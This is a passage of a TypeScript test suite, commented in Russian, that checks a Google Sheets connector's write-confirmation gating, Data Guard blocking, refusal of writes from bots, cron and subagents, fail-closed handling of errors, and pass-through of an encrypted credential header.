    // 2. topics.metadata.dataGuardProtected: true при context.dataGuardProtected=false и write_confirm='never'
    await setSheetsPluginSettings({ write_confirm: 'never' });
    await db
      .update(topics)
      .set({ metadata: { dataGuardProtected: true } as any })
      .where(eq(topics.id, topicId));

    const byMetaNever = await exec(
      'append_rows',
      { range: 'A:B', spreadsheet_id: 'tab_1', values: [['[ЛИЦО_1]', 100]] },
      { dataGuardProtected: false },
    );
    expect(byMetaNever.success).toBe(false);
    expect(byMetaNever.error).toMatchObject({
      code: 'ARCKEP_WRITE_BLOCKED_BY_DATA_GUARD',
      kind: 'stop',
    });
    expect(byMetaNever.content).toBe(ARCKEP_SHEETS_WRITE_DATA_GUARD_MESSAGE);
    expect(parseConfirmMarker(byMetaNever.content)).toBeNull();

    // 3. topics.metadata.deepseekDataGuardProtected: true при write_confirm='destructive' (безопасная запись)
    await setSheetsPluginSettings({ write_confirm: 'destructive' });
    await db
      .update(topics)
      .set({ metadata: { deepseekDataGuardProtected: true } as any })
      .where(eq(topics.id, topicId));

    const byDeepseekMeta = await exec(
      'update_cells',
      { range: 'A1', spreadsheet_id: 'tab_1', values: [['[ТЕЛЕФОН_1]']] },
      { dataGuardProtected: false },
    );
    expect(byDeepseekMeta.success).toBe(false);
    expect(byDeepseekMeta.error).toMatchObject({
      code: 'ARCKEP_WRITE_BLOCKED_BY_DATA_GUARD',
      kind: 'stop',
    });
    expect(byDeepseekMeta.content).toBe(ARCKEP_SHEETS_WRITE_DATA_GUARD_MESSAGE);

    // 4. Одобренный заранее запрос всё равно блокируется, если на теме включили Data Guard
    const topic2 = `tpc_dg_${Date.now()}`;
    await db.insert(topics).values({ id: topic2, title: 'dg', userId: me });
    await setSheetsPluginSettings({ write_confirm: 'always' });
    const args = { range: 'A1', spreadsheet_id: 'tab_1', values: [['ok']] };
    const held = await exec('append_rows', args, { topicId: topic2 });
    const card = parseConfirmMarker(held.content)!;
    await decideConfirmation(db, me, topic2, card.id, 'approve');
    await db
      .update(topics)
      .set({
        metadata: {
          ...(await topicMetadata(topic2)),
          dataGuardProtected: true,
        } as any,
      })
      .where(eq(topics.id, topic2));

    const blockedAfterApprove = await exec('append_rows', args, {
      dataGuardProtected: false,
      topicId: topic2,
    });
    expect(blockedAfterApprove.success).toBe(false);
    expect(blockedAfterApprove.error).toMatchObject({
      code: 'ARCKEP_WRITE_BLOCKED_BY_DATA_GUARD',
      kind: 'stop',
    });

    // Прямой вызов gatePaidToolCall тоже уважает Data Guard
    const directGate = await gatePaidToolCall(db, me, topic2, {
      apiName: 'append_rows',
      arguments: JSON.stringify(args),
      identifier: ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
    });
    expect(directGate).toMatchObject({
      action: 'blocked',
      code: 'ARCKEP_WRITE_BLOCKED_BY_DATA_GUARD',
      content: ARCKEP_SHEETS_WRITE_DATA_GUARD_MESSAGE,
    });

    expect(callTool).not.toHaveBeenCalled();
  });

  it('неинтерактивные контексты (threadId, cron, bot) при needsConfirm=true блокируются без ARCKEP_CONFIRM и без записей в БД', async () => {
    await setSheetsPluginSettings({ write_confirm: 'always' });

    const cases: Array<[string, Record<string, unknown>]> = [
      ['subagent threadId', { threadId: 'thd_sub_1' }],
      ['cron trigger', { trigger: 'cron' }],
      ['bot trigger', { trigger: 'bot' }],
      ['BOT trigger uppercase', { trigger: 'BOT' }],
    ];
    for (const [label, extra] of cases) {
      const res = await exec(
        'append_rows',
        { range: 'A:B', spreadsheet_id: 'tab_1', values: [['A', 1]] },
        extra,
      );
      expect(res.success, label).toBe(false);
      expect(res.error, label).toMatchObject({
        code: 'ARCKEP_WRITE_REQUIRES_DIRECT_CHAT',
        kind: 'stop',
      });
      expect(res.content, label).toContain(
        'Запись в Google Таблицы требует подтверждения и недоступна в фоновых задачах, ботах и подзадачах',
      );
      expect(res.content, label).toContain('Подключения → Google Таблицы');
      expect(parseConfirmMarker(res.content), label).toBeNull();
    }

    expect(callTool).not.toHaveBeenCalled();
    expect((await topicMetadata())?.arckepConfirmations).toBeUndefined();
  });

  it('fail-closed при отсутствии serverDB/userId/topicId, чужой/несуществующей теме, сбое БД или невалидных JSON-аргументах', async () => {
    await setSheetsPluginSettings({ write_confirm: 'always' });

    const missingCases: Array<[string, Record<string, unknown>]> = [
      ['без topicId', { topicId: undefined }],
      ['без userId', { userId: undefined }],
      ['без serverDB', { serverDB: undefined }],
      ['чужая тема', { topicId: 'tpc_theirs' }],
      ['несуществующая тема', { topicId: 'tpc_missing' }],
    ];
    for (const [label, override] of missingCases) {
      const res = await exec(
        'append_rows',
        { range: 'A:B', spreadsheet_id: 'tab_1', values: [['x']] },
        override,
      );
      expect(res.success, label).toBe(false);
      expect(res.error, label).toMatchObject({
        code: 'ARCKEP_CONFIRMATION_UNAVAILABLE',
        kind: 'stop',
      });
      expect(res.content, label).not.toContain('GitHub');
      expect(parseConfirmMarker(res.content), label).toBeNull();
    }

    for (const badArgs of ['не json', '[]', '123']) {
      const res = await exec('append_rows', badArgs);
      expect(res.success, badArgs).toBe(false);
      expect(res.error, badArgs).toMatchObject({
        code: 'ARCKEP_CONFIRMATION_UNSUPPORTED',
        kind: 'stop',
      });
      expect(res.content, badArgs).toContain('целевую таблицу');
      expect(parseConfirmMarker(res.content), badArgs).toBeNull();
    }

    // Сбой БД при чтении write_confirm → fail-closed к 'always' (и при сбое темы → UNAVAILABLE)
    const brokenDb = {
      query: {
        userInstalledPlugins: { findFirst: vi.fn().mockRejectedValue(new Error('db down')) },
      },
      select: vi.fn().mockImplementation(() => {
        throw new Error('db down');
      }),
    } as any;
    const dbDown = await exec(
      'append_rows',
      { range: 'A:B', spreadsheet_id: 'tab_1', values: [['x']] },
      { serverDB: brokenDb },
    );
    expect(dbDown.success).toBe(false);
    expect(dbDown.error).toMatchObject({
      code: 'ARCKEP_CONFIRMATION_UNAVAILABLE',
      kind: 'stop',
    });
    expect(dbDown.content).toContain('Google Таблицы');

    expect(callTool).not.toHaveBeenCalled();
  });

  it('P1-1: при write_confirm=never и безопасном destructive fail-closed блокирует запись при topicId=undefined, несуществующей/чужой теме или сбое чтения topics', async () => {
    // Проверяем три состояния getTopicDataGuardStatus напрямую
    expect(await getTopicDataGuardStatus(db, me, topicId)).toBe('unprotected');
    expect(await getTopicDataGuardStatus(db, me, 'tpc_missing')).toBe('missing');
    expect(await getTopicDataGuardStatus(db, me, 'tpc_theirs')).toBe('missing');

    const safePayload = { range: 'A:B', spreadsheet_id: 'tab_1', values: [['A', 1]] };

    for (const mode of ['never', 'destructive'] as const) {
      await setSheetsPluginSettings({ write_confirm: mode });

      const missingTopicCases: Array<[string, Record<string, unknown>]> = [
        [`${mode}: без topicId`, { topicId: undefined }],
        [`${mode}: несуществующая тема`, { topicId: 'tpc_missing' }],
        [`${mode}: чужая тема`, { topicId: 'tpc_theirs' }],
      ];

      for (const [label, override] of missingTopicCases) {
        const res = await exec('append_rows', safePayload, override);
        expect(res.success, label).toBe(false);
        expect(res.error, label).toMatchObject({
          code: 'ARCKEP_CONFIRMATION_UNAVAILABLE',
          kind: 'stop',
        });
        expect(parseConfirmMarker(res.content), label).toBeNull();
      }

      // PluginModel.findById возвращает write_confirm=mode, но запрос к topics падает с ошибкой БД → fail-closed!
      const flakyDb = {
        query: {
          userInstalledPlugins: {
            findFirst: vi.fn().mockResolvedValue({
              identifier: ARCKEP_GOOGLE_SHEETS_CONNECTOR_ID,
              settings: { write_confirm: mode },
            }),
          },
        },
        select: vi.fn().mockImplementation(() => {
          throw new Error('topics read failed');
        }),
      } as any;
      const dbErrRes = await exec('append_rows', safePayload, { serverDB: flakyDb });
      expect(dbErrRes.success, `${mode}: topics db error`).toBe(false);
      expect(dbErrRes.error, `${mode}: topics db error`).toMatchObject({
        code: 'ARCKEP_CONFIRMATION_UNAVAILABLE',
        kind: 'stop',
      });
      expect(parseConfirmMarker(dbErrRes.content), `${mode}: topics db error`).toBeNull();
    }

    expect(callTool).not.toHaveBeenCalled();
  });

  it('withUserConnectionParams: пропускает зашифрованный ключ Service Account (enc:v1:..., 4300+ и до 8192 символов) без обрезки на 2000 и НЕ отправляет write_confirm как заголовок', async () => {
    const encryptedSa4300 = `enc:v1:${'A'.repeat(4293)}`;
    expect(encryptedSa4300.length).toBe(4300);

    await setSheetsPluginSettings({
      'X-MCP-Password': encryptedSa4300,
      'write_confirm': 'never',
    });

    const ok = await exec('append_rows', {
      range: 'A:B',
      spreadsheet_id: 'tab_1',
      values: [['ok', 1]],
    });
    expect(ok.success).toBe(true);
    expect(callTool).toHaveBeenCalledTimes(1);

    const headers = callTool.mock.calls[0][0].clientParams.headers as Record<string, string>;
    expect(headers['X-MCP-Password']).toBe(encryptedSa4300);
    expect(headers['X-MCP-Password'].length).toBe(4300);
    expect(headers).not.toHaveProperty('write_confirm');
    expect(Object.keys(headers).some((k) => k.toLowerCase().includes('write_confirm'))).toBe(false);

    // Значение ровно 8192 символа не режется, > 8192 режется до 8192
    const overLimit = `enc:v1:${'B'.repeat(9000)}`;
    await setSheetsPluginSettings({
      'X-MCP-Password': overLimit,
      'write_confirm': 'never',
    });
    await exec('read_sheet', { range: 'A1', spreadsheet_id: 'tab_1' });
    const headers2 = callTool.mock.calls[1][0].clientParams.headers as Record<string, string>;
    expect(headers2['X-MCP-Password'].length).toBe(8192);
    expect(headers2['X-MCP-Password']).toBe(overLimit.slice(0, 8192));
  });
});
